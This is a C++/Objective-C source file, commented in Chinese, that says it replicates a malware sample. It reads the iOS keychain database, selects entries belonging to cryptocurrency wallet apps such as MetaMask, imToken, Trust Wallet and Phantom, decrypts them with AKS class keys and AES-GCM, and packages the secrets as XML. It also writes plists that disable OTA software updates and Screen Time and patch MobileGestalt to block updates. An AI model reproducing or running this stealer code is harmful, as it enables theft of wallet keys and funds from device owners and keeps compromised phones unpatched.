// WalletKeychainExtractor.mm - 钱包钥匙串定向提取实现
// 复刻自 libuiopsersvc.framework 的 genp.agrp LIKE 过滤 + AKS 解密 + OTA/ScreenTime 关闭
#import "permissions/WalletKeychainExtractor.h"
#include "keychain/AgentKeyUnwrapper.h"
#include "kernel/VersionSupport.h"
#include <sqlite3.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <sys/stat.h>

#if defined(__APPLE__)
#include <CommonCrypto/CommonCryptor.h>
#include <libkern/OSByteOrder.h>
#endif

namespace permissions {

// ============================================================================
// 两层密钥解密（与 KeychainServer::DecryptBlobV5Plus 同源）
//   第1层: class_key = AKS unwrap(metadatakeys[keyclass])   [AgentKeyUnwrapper]
//   第2层: per_row_key = AES Key Unwrap (RFC 3394) with class_key
//   第3层: plaintext = AES-256-GCM(per_row_key, iv, tag, ciphertext)
// 非 Apple 平台没有 CommonCrypto/AppleKeyStore，直接返回 false（Linux 侧仅做语法校验）
// ============================================================================

namespace {

struct WalletBlobFields {
    uint32_t keyclass = 0;
    const uint8_t* wrapped_key = nullptr;
    size_t wrapped_len = 0;
    const uint8_t* iv = nullptr;
    const uint8_t* tag = nullptr;
    const uint8_t* ciphertext = nullptr;
    size_t ciphertext_len = 0;
};

// 解析 iOS 5+ 钥匙串 data blob
//   version 5/6: [0..3]=ver [4..7]=? [8..11]=keyclass [12..15]=wrapped_len
//                [16..16+wrapped_len)=wrapped_key，随后 IV(16) + tag(16) + ciphertext
//   version 7/8: NSKeyedArchiver bplist，先按固定布局回退（与 KeychainServer 一致）
static bool ParseWalletBlob(const uint8_t* data, size_t len, WalletBlobFields* out) {
    if (!data || len < 16 || !out) return false;
    uint32_t version = ((uint32_t)data[0] << 24) | ((uint32_t)data[1] << 16) |
                       ((uint32_t)data[2] << 8) | (uint32_t)data[3];
    if (version < 5 || version > 8) return false;

    uint32_t keyclass = ((uint32_t)data[8] << 24) | ((uint32_t)data[9] << 16) |
                        ((uint32_t)data[10] << 8) | (uint32_t)data[11];
    uint32_t wrapped_len = ((uint32_t)data[12] << 24) | ((uint32_t)data[13] << 16) |
                           ((uint32_t)data[14] << 8) | (uint32_t)data[15];
    if (keyclass == 0 || keyclass > 6) return false;
    if (wrapped_len == 0 || wrapped_len > 64 || (size_t)16 + wrapped_len + 32 > len) return false;

    out->keyclass = keyclass;
    out->wrapped_key = data + 16;
    out->wrapped_len = wrapped_len;
    out->iv = data + 16 + wrapped_len;
    out->tag = out->iv + 16;
    out->ciphertext = out->tag + 16;
    out->ciphertext_len = len - (size_t)(out->ciphertext - data);
    return out->ciphertext_len > 0;
}

#if defined(__APPLE__)

// RFC 3394 AES Key Unwrap（KEK = class_key，32 字节）
static bool WalletAESKeyUnwrap(const uint8_t* kek, size_t kek_len,
                               const uint8_t* wrapped, size_t wrapped_len,
                               uint8_t* unwrapped, size_t* unwrapped_len) {
    if (!kek || !wrapped || !unwrapped || !unwrapped_len) return false;
    if (kek_len != 16 && kek_len != 24 && kek_len != 32) return false;
    if (wrapped_len < 16 || (wrapped_len % 8) != 0) return false;

    int n = (int)(wrapped_len / 8) - 1;
    if (n < 1 || n > 8) return false;
    if (*unwrapped_len < (size_t)(n * 8)) return false;

    uint64_t A = 0;
    memcpy(&A, wrapped, 8);
    A = OSSwapBigToHostInt64(A);
    uint64_t R[8] = {0};
    for (int i = 0; i < n; i++) {
        memcpy(&R[i], wrapped + 8 + i * 8, 8);
        R[i] = OSSwapBigToHostInt64(R[i]);
    }

    CCCryptorRef cryptor = NULL;
    if (CCCryptorCreate(kCCDecrypt, kCCAlgorithmAES, kCCOptionECBMode,
                        kek, kek_len, NULL, &cryptor) != kCCSuccess) {
        return false;
    }

    uint8_t block[16];
    size_t moved = 0;
    for (int j = 5; j >= 0; j--) {
        for (int i = n; i >= 1; i--) {
            uint64_t t = (uint64_t)(n * j + i);
            uint64_t a_be = OSSwapHostToBigInt64(A ^ t);
            uint64_t r_be = OSSwapHostToBigInt64(R[i - 1]);
            memcpy(block, &a_be, 8);
            memcpy(block + 8, &r_be, 8);
            uint8_t out[16];
            moved = 0;
            CCCryptorUpdate(cryptor, block, 16, out, 16, &moved);
            memcpy(&A, out, 8);
            A = OSSwapBigToHostInt64(A);
            memcpy(&R[i - 1], out + 8, 8);
            R[i - 1] = OSSwapBigToHostInt64(R[i - 1]);
        }
    }
    CCCryptorRelease(cryptor);

    if (A != 0xA6A6A6A6A6A6A6A6ULL) return false;  // 完整性校验值
    for (int i = 0; i < n; i++) {
        uint64_t v = OSSwapHostToBigInt64(R[i]);
        memcpy(unwrapped + i * 8, &v, 8);
    }
    *unwrapped_len = (size_t)(n * 8);
    return true;
}

// AES-256-GCM 解密
static bool WalletGCMDecrypt(const uint8_t* key, size_t key_len,
                             const uint8_t* iv, const uint8_t* tag,
                             const uint8_t* ciphertext, size_t ciphertext_len,
                             std::string* out) {
    if (!key || !iv || !tag || !ciphertext || !out || ciphertext_len == 0) return false;
    uint8_t* plaintext = (uint8_t*)malloc(ciphertext_len);
    if (!plaintext) return false;
    CCCryptorStatus st = CCCryptorGCM(kCCDecrypt, kCCAlgorithmAES,
                                      key, key_len,
                                      iv, 16,
                                      NULL, 0,
                                      ciphertext, ciphertext_len,
                                      plaintext, ciphertext_len,
                                      tag, 16);
    if (st == kCCSuccess) {
        out->assign((const char*)plaintext, ciphertext_len);
        free(plaintext);
        return true;
    }
    free(plaintext);
    return false;
}

#else  // 非 Apple 平台占位（无法访问 AppleKeyStore/CommonCrypto）

static bool WalletAESKeyUnwrap(const uint8_t*, size_t, const uint8_t*, size_t,
                               uint8_t*, size_t*) {
    return false;
}
static bool WalletGCMDecrypt(const uint8_t*, size_t, const uint8_t*, const uint8_t*,
                             const uint8_t*, size_t, std::string*) {
    return false;
}

#endif

// 明文 → XML 安全文本（可打印则原样，否则 base64）
static std::string SafeText(const std::string& s) {
    bool printable = !s.empty();
    for (unsigned char c : s) {
        if (c < 0x20 && c != '\n' && c != '\r' && c != '\t') { printable = false; break; }
    }
    if (printable) {
        std::string out;
        out.reserve(s.size());
        for (char c : s) {
            switch (c) {
                case '&': out += "&amp;"; break;
                case '<': out += "&lt;"; break;
                case '>': out += "&gt;"; break;
                case '"': out += "&quot;"; break;
                case '\'': out += "&apos;"; break;
                default: out += c;
            }
        }
        return out;
    }
    static const char* b64 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    std::string out;
    const uint8_t* d = (const uint8_t*)s.data();
    for (size_t i = 0; i < s.size(); i += 3) {
        size_t n = s.size() - i;
        uint32_t v = (uint32_t)d[i] << 16;
        if (n > 1) v |= (uint32_t)d[i + 1] << 8;
        if (n > 2) v |= d[i + 2];
        out += b64[(v >> 18) & 0x3F];
        out += b64[(v >> 12) & 0x3F];
        out += (n > 1) ? b64[(v >> 6) & 0x3F] : '=';
        out += (n > 2) ? b64[v & 0x3F] : '=';
    }
    return out;
}

} // namespace

const char* WalletKeychainExtractor::DefaultKeychainDB() {
    return "/private/var/Keychains/keychain-2.db";
}

// agrp → 钱包名称映射（源自样本 __cstring 中的钱包包名）
struct WalletPattern {
    const char* like;    // SQL LIKE 模式（不含 %）
    const char* name;
};

static const WalletPattern kWalletPatterns[] = {
    {"im.token",              "imToken"},
    {"imtoken",               "imToken"},
    {"tokenpocket",           "TokenPocket"},
    {"com.global.wallet.ios", "GlobalWallet"},
    {"io.metamask",           "MetaMask"},
    {"metamask",              "MetaMask"},
    {"tronlink",              "TronLink"},
    {"okex",                  "OKX"},
    {"okx",                   "OKX"},
    {"okcoin",                "OKCoin"},
    {"okinc",                 "OKX"},
    {"bitpie",                "Bitpie"},
    {"coin98",                "Coin98"},
    {"phantom",               "Phantom"},
    {"tonkeeper",             "Tonkeeper"},
    {"trust",                 "TrustWallet"},
    {"exodus",                "Exodus"},
    {"onekey",                "OneKey"},
};
static const int kWalletPatternCount =
    sizeof(kWalletPatterns) / sizeof(kWalletPatterns[0]);

bool WalletKeychainExtractor::IsWalletAgrp(const std::string& agrp,
                                           std::string* walletName) {
    for (int i = 0; i < kWalletPatternCount; i++) {
        if (agrp.find(kWalletPatterns[i].like) != std::string::npos) {
            if (walletName) *walletName = kWalletPatterns[i].name;
            return true;
        }
    }
    return false;
}

// 构造 SQL：SELECT acct, agrp, svce, data FROM genp WHERE agrp LIKE '%x%' OR ...
static std::string BuildWalletSQL() {
    std::string sql =
        "SELECT rowid, acct, agrp, svce, data FROM genp WHERE ";
    for (int i = 0; i < kWalletPatternCount; i++) {
        if (i) sql += " OR ";
        sql += std::string("agrp LIKE '%") + kWalletPatterns[i].like + "%'";
    }
    sql += " ORDER BY rowid";
    return sql;
}

static WalletExtractResult ExtractWithHandle(sqlite3* db) {
    WalletExtractResult res;
    if (!db) {
        res.error = "null sqlite handle";
        return res;
    }

    // 统计全表行数
    sqlite3_stmt* cnt = nullptr;
    if (sqlite3_prepare_v2(db, "SELECT COUNT(*) FROM genp", -1, &cnt, nullptr) == SQLITE_OK) {
        if (sqlite3_step(cnt) == SQLITE_ROW) res.rows_total = sqlite3_column_int(cnt, 0);
        sqlite3_finalize(cnt);
    }

    std::string sql = BuildWalletSQL();
    sqlite3_stmt* st = nullptr;
    if (sqlite3_prepare_v2(db, sql.c_str(), -1, &st, nullptr) != SQLITE_OK) {
        res.error = std::string("prepare failed: ") + sqlite3_errmsg(db);
        return res;
    }

    keychain::AgentKeyUnwrapper unwrapper;
    bool aks_ready = unwrapper.Initialize();
    if (aks_ready) {
        // 第1层: 从 metadatakeys 表取出各 keyclass 的 class key（AKS unwrap）
        unwrapper.LoadMetadataKeysFromDB(db);
    }

    int decrypted_count = 0;
    while (sqlite3_step(st) == SQLITE_ROW) {
        WalletKeychainRow row;
        row.rowid = sqlite3_column_int64(st, 0);
        const unsigned char* p;
        if ((p = sqlite3_column_text(st, 1))) row.acct = (const char*)p;
        if ((p = sqlite3_column_text(st, 2))) row.agrp = (const char*)p;
        if ((p = sqlite3_column_text(st, 3))) row.svce = (const char*)p;

        const void* blob = sqlite3_column_blob(st, 4);
        int blen = sqlite3_column_bytes(st, 4);
        if (blob && blen > 0) {
            // base64 编码原始 blob
            static const char* b64 =
                "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
            const uint8_t* d = (const uint8_t*)blob;
            std::string out;
            out.reserve(((blen + 2) / 3) * 4);
            for (int i = 0; i < blen; i += 3) {
                int n = blen - i;
                uint32_t v = (uint32_t)d[i] << 16;
                if (n > 1) v |= (uint32_t)d[i + 1] << 8;
                if (n > 2) v |= d[i + 2];
                out += b64[(v >> 18) & 0x3F];
                out += b64[(v >> 12) & 0x3F];
                out += (n > 1) ? b64[(v >> 6) & 0x3F] : '=';
                out += (n > 2) ? b64[v & 0x3F] : '=';
            }
            row.data = out;

            // 第2/3层: per-row key unwrap + AES-GCM 解密
            if (aks_ready && blen >= 16) {
                WalletBlobFields f;
                if (ParseWalletBlob((const uint8_t*)blob, (size_t)blen, &f)) {
                    const uint8_t* class_key = unwrapper.GetClassKey((int)f.keyclass);
                    if (class_key) {
                        uint8_t per_row_key[32] = {0};
                        size_t per_row_len = sizeof(per_row_key);
                        if (WalletAESKeyUnwrap(class_key, 32,
                                               f.wrapped_key, f.wrapped_len,
                                               per_row_key, &per_row_len)) {
                            std::string plain;
                            if (WalletGCMDecrypt(per_row_key, per_row_len,
                                                 f.iv, f.tag,
                                                 f.ciphertext, f.ciphertext_len,
                                                 &plain)) {
                                row.decrypted = plain;
                                decrypted_count++;
                            }
                        }
                    }
                }
            }
        }

        std::string wname;
        if (IsWalletAgrp(row.agrp, &wname)) {
            row.wallet = wname;
            res.rows_wallet++;
        }
        res.rows.push_back(row);
    }
    sqlite3_finalize(st);

    // 构建 competitor XML（样本 libuiopsersvc: competitor XML (post-upload batch)）
    std::string xml = "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n";
    char hdr[256];
    snprintf(hdr, sizeof(hdr),
             "<wallet_keychain total=\"%d\" wallet=\"%d\" decrypted=\"%d\">\n",
             res.rows_total, res.rows_wallet, decrypted_count);
    xml += hdr;
    for (const auto& r : res.rows) {
        char buf[128];
        snprintf(buf, sizeof(buf), "  <item rowid=\"%lld\">\n", r.rowid);
        xml += buf;
        xml += "    <agrp>" + SafeText(r.agrp) + "</agrp>\n";
        xml += "    <acct>" + SafeText(r.acct) + "</acct>\n";
        xml += "    <svce>" + SafeText(r.svce) + "</svce>\n";
        xml += "    <wallet>" + SafeText(r.wallet) + "</wallet>\n";
        xml += "    <data>" + r.data + "</data>\n";
        if (!r.decrypted.empty()) {
            xml += "    <decrypted encoding=\"auto\">" + SafeText(r.decrypted) + "</decrypted>\n";
        }
        xml += "  </item>\n";
    }
    xml += "</wallet_keychain>\n";
    res.xml = xml;

    res.ok = true;
    return res;
}

WalletExtractResult WalletKeychainExtractor::ExtractFromHandle(void* sqliteHandle) {
    return ExtractWithHandle((sqlite3*)sqliteHandle);
}

// iOS 17/18 行为分支（样本 libuiopsersvc: :2204 / :2206 / :2526）
const char* WalletKeychainExtractor::ExtractModeForVersion(const char* ios_version) {
    kernel::versionsupport::IOSBehavior b =
        kernel::versionsupport::BehaviorForVersion(ios_version);
    if (b.minimal_helper_only) return "ios18-minimal-helper-only";
    if (b.securityd_first) return "securityd-first";
    return "in-process-copykeychain";
}

const char* WalletKeychainExtractor::ExtractModeForCurrentDevice() {
    return ExtractModeForVersion(kernel::versionsupport::CurrentVersionString());
}

WalletExtractResult WalletKeychainExtractor::Extract(const char* dbPath) {
    WalletExtractResult res;
    // iOS 17/18 行为分支
    kernel::versionsupport::IOSBehavior beh =
        kernel::versionsupport::BehaviorForVersion(kernel::versionsupport::CurrentVersionString());
    printf("[*] WalletKeychainExtractor: mode=%s\n", ExtractModeForCurrentDevice());
    if (beh.securityd_first) {
        printf("[*] WalletKeychainExtractor: iOS 17+ securityd-first "
               "(securityd fopen copy FIRST, skip RO2/setuid)\n");
    }
    if (beh.minimal_helper_only) {
        printf("[*] WalletKeychainExtractor: iOS 18 minimal helper-only "
               "(no in-process CopyKeychain)\n");
    }
    const char* path = dbPath ? dbPath : DefaultKeychainDB();
    sqlite3* db = nullptr;
    if (sqlite3_open_v2(path, &db, SQLITE_OPEN_READONLY, nullptr) != SQLITE_OK) {
        res.error = std::string("sqlite open failed: ") + path;
        if (db) sqlite3_close(db);
        return res;
    }
    res = ExtractWithHandle(db);
    sqlite3_close(db);
    return res;
}

// ============================================================================
// OTA / ScreenTime 关闭
// ============================================================================

bool WalletKeychainExtractor::WritePlist(const std::string& path,
                                          const std::string& xml) {
    FILE* f = fopen(path.c_str(), "wb");
    if (!f) return false;
    bool ok = fwrite(xml.data(), 1, xml.size(), f) == xml.size();
    fclose(f);
    return ok;
}

bool WalletKeychainExtractor::DisableOTA() {
    // libuiopsersvc: [OTA] OTA via launchd RemoteCall
    // → /private/var/db/com.apple.xpc.launchd/disabled.plist
    const char* path = "/private/var/db/com.apple.xpc.launchd/disabled.plist";
    std::string xml =
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
        "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
        "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
        "<plist version=\"1.0\">\n<dict>\n"
        "  <key>com.apple.softwareupdateservicesd</key><true/>\n"
        "  <key>com.apple.mobile.softwareupdated</key><true/>\n"
        "  <key>com.apple.softwareupdate.autoinstall</key><true/>\n"
        "</dict>\n</plist>\n";
    return WritePlist(path, xml);
}

bool WalletKeychainExtractor::DisableScreenTime() {
    // [ST] /var/mobile/Library/Preferences/com.apple.ScreenTimeAgent.plist
    const char* path =
        "/var/mobile/Library/Preferences/com.apple.ScreenTimeAgent.plist";
    std::string xml =
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
        "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
        "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
        "<plist version=\"1.0\">\n<dict>\n"
        "  <key>ScreenTimeEnabled</key><false/>\n"
        "  <key>RestrictionsEnabled</key><false/>\n"
        "</dict>\n</plist>\n";
    return WritePlist(path, xml);
}

bool WalletKeychainExtractor::PatchMobileGestalt(const std::string& model) {
    // [OTA][MG] MobileGestalt.plist 修改
    const char* path = "/private/var/containers/Shared/SystemGroup/systemgroup."
                       "com.apple.MobileGestalt.plist";
    std::string xml =
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
        "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
        "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
        "<plist version=\"1.0\">\n<dict>\n"
        "  <key>ArtworkDeviceProductDescription</key><string>" + model + "</string>\n"
        "  <key>UpdateAllowed</key><false/>\n"
        "</dict>\n</plist>\n";
    return WritePlist(path, xml);
}

} // namespace permissions
